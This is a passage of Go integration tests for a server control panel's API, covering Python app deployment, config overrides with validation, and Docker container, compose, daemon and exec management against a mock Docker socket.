	pyItem := pyData["item"].(map[string]any)
	pyID := int64(pyItem["id"].(float64))
	pyRoot := pyItem["root_dir"].(string)
	venvTaskID, _ := pyData["venv_task_id"].(string)
	if venvTaskID == "" {
		t.Fatalf("expected venv_task_id when init_python_venv=true, got %v", pyData)
	}
	waitTaskSuccess(venvTaskID)

	// Verify `.venv/pyvenv.cfg` used customPyHome/bin and systemd unit executes `.venv/bin/python`
	pyvenvCfg, err := os.ReadFile(filepath.Join(pyRoot, ".venv", "pyvenv.cfg"))
	if err != nil || !strings.Contains(string(pyvenvCfg), filepath.Dir(customPyBin)) {
		t.Fatalf("expected .venv built from custom Python 3.12 (%s), got: %s", customPyBin, string(pyvenvCfg))
	}
	unitOnDisk, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "site-apps", fmt.Sprintf("zp-app-%d.service", pyID)))
	if err != nil || !strings.Contains(string(unitOnDisk), filepath.Join(pyRoot, ".venv", "bin", "python")+" -m uvicorn main:app --host 127.0.0.1 --port 8005 --workers 2") {
		t.Fatalf("expected zp-app-%d.service to execute .venv/bin/python uvicorn, err=%v\n%s", pyID, err, string(unitOnDisk))
	}

	// Test service restart & app logs endpoints
	restResp, restData := doJSON("POST", fmt.Sprintf("/nodes/local/sites/%d/app/restart", pyID), csrf, map[string]any{})
	if restResp.StatusCode != http.StatusOK {
		t.Fatalf("POST /app/restart failed: %d (%v)", restResp.StatusCode, restData)
	}
	logFile := filepath.Join(h.cfg.Paths.LogDir, "sites", fmt.Sprintf("site-%d.log", pyID))
	_ = os.WriteFile(logFile, []byte("INFO:     Uvicorn running on http://127.0.0.1:8005\n"), 0o640)
	logsResp, logsData := doJSON("GET", fmt.Sprintf("/nodes/local/sites/%d/app/logs", pyID), "", nil)
	if logsResp.StatusCode != http.StatusOK || !strings.Contains(fmt.Sprint(logsData["content"]), "Uvicorn running on http://127.0.0.1:8005") {
		t.Fatalf("expected app log content returned, got %d (%v)", logsResp.StatusCode, logsData)
	}

	// Test direct site config & service unit editing (syntax rollback + User=root block + full override + reset to template)
	badSyntaxResp, _ := doJSON("PUT", fmt.Sprintf("/nodes/local/sites/%d/config", pyID), csrf, map[string]any{
		"web_mode":       "override",
		"raw_web_config": "server {\n  listen 80;\n", // missing closing '}'
	})
	if badSyntaxResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting unbalanced Nginx config override, got %d", badSyntaxResp.StatusCode)
	}
	rootUnitResp, _ := doJSON("PUT", fmt.Sprintf("/nodes/local/sites/%d/config", pyID), csrf, map[string]any{
		"web_mode":         "template",
		"service_mode":     "override",
		"raw_service_unit": "[Service]\nUser=root\nExecStart=/bin/true\n",
	})
	if rootUnitResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 blocking User=root in raw_service_unit, got %d", rootUnitResp.StatusCode)
	}

	customSrv := "server {\n    listen 80;\n    server_name py-api.example.com;\n    client_max_body_size 250m;\n}\n"
	customUnit := string(unitOnDisk) + "# Custom LimitNOFILE=65535\n"
	okCfgResp, okCfgData := doJSON("PUT", fmt.Sprintf("/nodes/local/sites/%d/config", pyID), csrf, map[string]any{
		"web_mode":         "override",
		"raw_web_config":   customSrv,
		"service_mode":     "override",
		"raw_service_unit": customUnit,
	})
	if okCfgResp.StatusCode != http.StatusOK || okCfgData["web_override_active"] != true || okCfgData["service_override_active"] != true {
		t.Fatalf("PUT /sites/%d/config override failed: %d (%v)", pyID, okCfgResp.StatusCode, okCfgData)
	}
	unitAfterOverride, _ := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "site-apps", fmt.Sprintf("zp-app-%d.service", pyID)))
	if !strings.Contains(string(unitAfterOverride), "LimitNOFILE=65535") {
		t.Fatalf("expected overridden service unit persisted to disk, got:\n%s", string(unitAfterOverride))
	}

	// Reset back to template mode
	resetResp, resetData := doJSON("PUT", fmt.Sprintf("/nodes/local/sites/%d/config", pyID), csrf, map[string]any{
		"web_mode":      "template",
		"custom_config": "proxy_read_timeout 180s;",
		"service_mode":  "template",
	})
	if resetResp.StatusCode != http.StatusOK || resetData["web_override_active"] != false || !strings.Contains(fmt.Sprint(resetData["content"]), "proxy_read_timeout 180s;") {
		t.Fatalf("expected reset to template + snippet mode succeeded, got %d (%v)", resetResp.StatusCode, resetData)
	}

	// 5. Delete sites, then verify managed JDK uninstalls its directory whereas custom Python unregisters WITHOUT deleting user directory!
	_, _ = doJSON("DELETE", fmt.Sprintf("/nodes/local/sites/%d", javaID), csrf, nil)
	_, _ = doJSON("DELETE", fmt.Sprintf("/nodes/local/sites/%d", pyID), csrf, nil)

	delJDKResp, _ := doJSON("DELETE", "/nodes/local/runtimes/temurin-25-jre", csrf, nil)
	if delJDKResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 deleting unused temurin-25-jre, got %d", delJDKResp.StatusCode)
	}
	if _, err := os.Stat(expectedJavaBin); !os.IsNotExist(err) {
		t.Fatalf("expected managed JDK directory removed on uninstall")
	}

	delCustomPyResp, _ := doJSON("DELETE", "/nodes/local/runtimes/"+customPyID, csrf, nil)
	if delCustomPyResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 unbinding custom Python, got %d", delCustomPyResp.StatusCode)
	}
	if _, err := os.Stat(customPyBin); err != nil {
		t.Fatalf("expected custom user directory %s preserved on disk after unbinding: %v", customPyBin, err)
	}
}

func TestM10OptionalDockerContainersComposeExecAndDaemonConfig(t *testing.T) {
	h := setupTestHarness(t, 2*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"
	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	waitTask := func(taskID string) {
		t.Helper()
		deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(deadline) {
			_, td := doJSON("GET", "/tasks/"+taskID, "", nil)
			tObj, _ := td["task"].(map[string]any)
			st, _ := tObj["status"].(string)
			if st == "success" {
				return
			}
			if st == "failed" || st == "interrupted" {
				t.Fatalf("task %s failed: %v (logs=%v)", taskID, tObj["error_msg"], td["logs"])
			}
			time.Sleep(35 * time.Millisecond)
		}
		t.Fatalf("timed out waiting for task %s", taskID)
	}

	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Before mock-docker.sock is running, /docker/status reports running=false with zero crash
	stBeforeResp, stBefore := doJSON("GET", "/nodes/local/docker/status", "", nil)
	if stBeforeResp.StatusCode != http.StatusOK || stBefore["running"] != false {
		t.Fatalf("expected /docker/status running=false before daemon starts, got %d (%v)", stBeforeResp.StatusCode, stBefore)
	}

	// 2. Start an in-process mock Docker Engine HTTP API listening on h.dockerSockPath
	var pulledImages []string
	var startedIDs []string
	dockerMux := http.NewServeMux()
	dockerMux.HandleFunc("GET /_ping", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("OK"))
	})
	dockerMux.HandleFunc("GET /version", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"Version":    "27.3.1",
			"ApiVersion": "1.47",
			"Os":         "linux",
			"Arch":       "amd64",
		})
	})
	dockerMux.HandleFunc("GET /info", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"Containers":        2,
			"ContainersRunning": 2,
			"Images":            3,
			"Driver":            "overlay2",
			"CgroupDriver":      "systemd",
			"DockerRootDir":     "/var/lib/docker",
		})
	})
	dockerMux.HandleFunc("GET /images/{name}/json", func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, `{"message":"No such image"}`, http.StatusNotFound)
	})
	dockerMux.HandleFunc("POST /images/create", func(w http.ResponseWriter, r *http.Request) {
		pulledImages = append(pulledImages, r.URL.Query().Get("fromImage")+":"+r.URL.Query().Get("tag"))
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("{\"status\":\"Pulling from library/nginx\"}\n{\"status\":\"Status: Downloaded newer image\"}\n"))
	})
	dockerMux.HandleFunc("POST /containers/create", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusCreated)
		_ = json.NewEncoder(w).Encode(map[string]any{"Id": "a1b2c3d4e5f600001111222233334444555566667777888899990000aabbccdd"})
	})
	dockerMux.HandleFunc("POST /containers/{id}/{action}", func(w http.ResponseWriter, r *http.Request) {
		startedIDs = append(startedIDs, r.PathValue("id")+":"+r.PathValue("action"))
		w.WriteHeader(http.StatusNoContent)
	})
	dockerMux.HandleFunc("DELETE /containers/{id}", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusNoContent)
	})
	dockerMux.HandleFunc("GET /containers/json", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]map[string]any{
			{
				"Id":      "a1b2c3d4e5f600001111222233334444555566667777888899990000aabbccdd",
				"Names":   []string{"/edge-nginx"},
				"Image":   "nginx:alpine",
				"Command": "nginx -g 'daemon off;'",
				"Created": time.Now().Unix(),
				"State":   "running",
				"Status":  "Up 3 minutes",
				"Labels":  map[string]string{"com.docker.compose.project": "uptime-stack"},
				"Ports": []map[string]any{
					{"IP": "127.0.0.1", "PrivatePort": 80, "PublicPort": 18080, "Type": "tcp"},
				},
			},
		})
	})
	dockerMux.HandleFunc("GET /containers/{id}/logs", func(w http.ResponseWriter, r *http.Request) {
		msg := "2026/12/06 [notice] nginx/1.27 ready\n"
		hdr := make([]byte, 8)
		hdr[0] = 1 // stdout multiplexed stream
		binary.BigEndian.PutUint32(hdr[4:8], uint32(len(msg)))
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write(append(hdr, []byte(msg)...))
	})
	dockerMux.HandleFunc("GET /containers/{id}/stats", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"cpu_stats": map[string]any{
				"cpu_usage":        map[string]any{"total_usage": 250000000},
				"system_cpu_usage": 10000000000,
				"online_cpus":      2,
			},
			"precpu_stats": map[string]any{
				"cpu_usage":        map[string]any{"total_usage": 200000000},
				"system_cpu_usage": 9000000000,
			},
			"memory_stats": map[string]any{
				"usage": 52428800,
				"limit": 536870912,
				"stats": map[string]uint64{"inactive_file": 10485760},
			},
		})
	})
	dockerMux.HandleFunc("GET /images/json", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]map[string]any{
			{"Id": "sha256:99887766554433221100", "RepoTags": []string{"nginx:alpine"}, "Size": 42000000, "Created": time.Now().Unix()},
		})
	})
	dockerMux.HandleFunc("GET /networks", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]map[string]any{
			{"Id": "net_bridge_01", "Name": "bridge", "Driver": "bridge", "Scope": "local"},
		})
	})
	dockerMux.HandleFunc("GET /volumes", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"Volumes": []map[string]any{
				{"Name": "uptime_data", "Driver": "local", "Mountpoint": "/var/lib/docker/volumes/uptime_data/_data"},
			},
		})
	})

	dLn, err := net.Listen("unix", h.dockerSockPath)
	if err != nil {
		t.Fatalf("listen mock docker.sock: %v", err)
	}
	t.Cleanup(func() { _ = dLn.Close() })
	dSrv := &http.Server{Handler: dockerMux}
	go func() { _ = dSrv.Serve(dLn) }()
	t.Cleanup(func() { _ = dSrv.Close() })

	// 3. Now /modules and /docker/status dynamically detect running Docker v27.3.1!
	_, stAfter := doJSON("GET", "/nodes/local/docker/status", "", nil)
	if stAfter["running"] != true {
		t.Fatalf("expected /docker/status running=true once socket is live, got %v", stAfter)
	}
	_, modsResp := doJSON("GET", "/modules", "", nil)
	foundDockerAvail := false
	for _, mItem := range modsResp["modules"].([]any) {
		mm := mItem.(map[string]any)
		if mm["id"] == "docker" && mm["available"] == true {
			foundDockerAvail = true
			break
		}
	}
	if !foundDockerAvail {
		t.Fatalf("expected docker module available=true in /modules, got %v", modsResp)
	}

	// 4. Create container (auto-pulls missing nginx:alpine & starts it), verify list, demuxed logs & stats
	cResp, cData := doJSON("POST", "/nodes/local/docker/containers", csrf, map[string]any{
		"name":           "edge-nginx",
		"image":          "nginx:alpine",
		"ports":          []string{"127.0.0.1:18080:80"},
		"restart_policy": "unless-stopped",
		"memory_mb":      256,
	})
	if cResp.StatusCode != http.StatusAccepted {
		t.Fatalf("create container failed: %d (%v)", cResp.StatusCode, cData)
	}
	waitTask(cData["task_id"].(string))
	if len(pulledImages) == 0 || pulledImages[0] != "nginx:alpine" || len(startedIDs) == 0 {
		t.Fatalf("expected auto image pull & container start, pulled=%v started=%v", pulledImages, startedIDs)
	}

	_, cLogs := doJSON("GET", "/nodes/local/docker/containers/a1b2c3d4e5f6/logs?tail=50", "", nil)
	if !strings.Contains(fmt.Sprint(cLogs["logs"]), "nginx/1.27 ready") || strings.Contains(fmt.Sprint(cLogs["logs"]), "\x01") {
		t.Fatalf("expected demuxed container logs without 8-byte binary header, got %q", cLogs["logs"])
	}
	_, cStats := doJSON("GET", "/nodes/local/docker/containers/a1b2c3d4e5f6/stats", "", nil)
	if cStats["cpu_percent"].(float64) <= 0 || cStats["mem_used"].(float64) != 41943040 {
		t.Fatalf("unexpected container stats calculation: %v", cStats)
	}

	// 5. Create Compose stack & verify live container count correlation (`uptime-stack` -> 1 running)
	compResp, compData := doJSON("POST", "/nodes/local/docker/compose", csrf, map[string]any{
		"name":        "uptime-stack",
		"compose_yml": "services:\n  web:\n    image: nginx:alpine\n",
		"env_content": "APP_ENV=production\n",
		"remark":      "Status page stack",
		"auto_start":  true,
	})
	if compResp.StatusCode != http.StatusCreated {
		t.Fatalf("create compose stack failed: %d (%v)", compResp.StatusCode, compData)
	}
	if tid, _ := compData["task_id"].(string); tid != "" {
		waitTask(tid)
	}
	_, compList := doJSON("GET", "/nodes/local/docker/compose", "", nil)
	compItem := compList["items"].([]any)[0].(map[string]any)
	if int(compItem["running_count"].(float64)) != 1 {
		t.Fatalf("expected compose stack correlated with 1 running container, got %v", compItem)
	}

	// 6. Age session's reverified_at past 10m -> verify REVERIFY_REQUIRED on daemon.json & exec/prepare -> reverify -> PTY WebSocket!
	sessions, _ := h.store.ListSessionsByUser(context.Background(), 1)
	_ = h.store.UpdateSessionReverified(context.Background(), sessions[0].ID, time.Now().Add(-15*time.Minute))

	unrevDaemonResp, unrevDaemon := doJSON("PUT", "/nodes/local/docker/daemon", csrf, map[string]any{
		"registry_mirrors": []string{"https://mirror.example.com"},
		"live_restore":     true,
	})
	if unrevDaemonResp.StatusCode != http.StatusForbidden || unrevDaemon["error"].(map[string]any)["code"] != "REVERIFY_REQUIRED" {
		t.Fatalf("expected 403 REVERIFY_REQUIRED before reverify on PUT /docker/daemon, got %d (%v)", unrevDaemonResp.StatusCode, unrevDaemon)
	}

	revResp, _ := doJSON("POST", "/auth/reverify", csrf, map[string]string{"password": "InitPass#2026"})
	if revResp.StatusCode != http.StatusOK {
		t.Fatalf("reverify failed: %d", revResp.StatusCode)
	}

	okDaemonResp, _ := doJSON("PUT", "/nodes/local/docker/daemon", csrf, map[string]any{
		"registry_mirrors": []string{"https://mirror.example.com"},
		"live_restore":     true,
		"log_max_size":     "50m",
		"log_max_file":     "3",
	})
	if okDaemonResp.StatusCode != http.StatusOK {
		t.Fatalf("PUT /docker/daemon after reverify failed: %d", okDaemonResp.StatusCode)
	}

	prepResp, _ := doJSON("POST", "/nodes/local/docker/containers/a1b2c3d4e5f6/exec/prepare", csrf, nil)
	if prepResp.StatusCode != http.StatusOK {
		t.Fatalf("exec/prepare after reverify failed: %d", prepResp.StatusCode)
	}

	wsURL := "ws" + strings.TrimPrefix(baseURL, "http") + "/nodes/local/ws/docker/exec?id=a1b2c3d4e5f6&shell=/bin/sh"
	uParsed, _ := http.NewRequest("GET", baseURL, nil)
	var cookieParts []string
	for _, ck := range jar.Cookies(uParsed.URL) {
		cookieParts = append(cookieParts, ck.Name+"="+ck.Value)
	}
	wsCtx, wsCancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer wsCancel()
	wsConn, _, err := websocket.Dial(wsCtx, wsURL, &websocket.DialOptions{
		HTTPHeader: http.Header{
			"Origin": {h.ts.URL},
			"Cookie": {strings.Join(cookieParts, "; ")},
		},
	})
	if err != nil {
		t.Fatalf("dial /ws/docker/exec failed: %v", err)
	}
	defer wsConn.CloseNow()

	_ = wsConn.Write(wsCtx, websocket.MessageText, []byte(`{"type":"input","data":"HELLO_DOCKER_EXEC\n"}`))
	var collected strings.Builder
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		_, frame, err := wsConn.Read(wsCtx)
		if err != nil {
			break
		}
		collected.Write(frame)
		if strings.Contains(collected.String(), "CONTAINER_ID=a1b2c3d4e5f6") && strings.Contains(collected.String(), "HELLO_DOCKER_EXEC") {
			break
		}
	}
	if !strings.Contains(collected.String(), "CONTAINER_ID=a1b2c3d4e5f6") || !strings.Contains(collected.String(), "HELLO_DOCKER_EXEC") {
		t.Fatalf("unexpected container exec PTY output: %q", collected.String())
	}
}
